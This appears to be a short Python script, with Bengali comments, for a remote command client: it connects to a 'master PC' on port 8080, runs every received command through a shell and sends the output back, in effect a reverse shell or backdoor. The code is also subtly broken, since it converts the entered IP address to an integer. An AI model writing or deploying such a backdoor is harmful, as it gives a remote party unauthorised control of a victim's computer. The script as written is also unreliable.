import socket
import subprocess
import os

def start_client():
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    # এখানে 'তোমার_আইপি' এর জায়গায় মাস্টার পিসির আইপি বসাও
    # যদি একই পিসিতে পরীক্ষা করো তবে '127.0.0.1' দিতে পারো
    master_ip =int(input()) 
    client.connect((master_ip, 8080))

    while True:
        command = client.recv(1024).decode()
        
        if command.lower() == "exit":
            break
        
        # ফাইল দেখার বা কমান্ড চালানোর অংশ
        try:
            # shell=True দিয়ে কমান্ড এক্সিকিউট করা
            proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            output = proc.stdout.read() + proc.stderr.read()
            
            if not output:
                client.send(b"[+] Command executed (No output)")
            else:
                client.send(output)
        except Exception as e:
            client.send(str(e).encode())

    client.close()

if __name__ == "__main__":
    start_client()
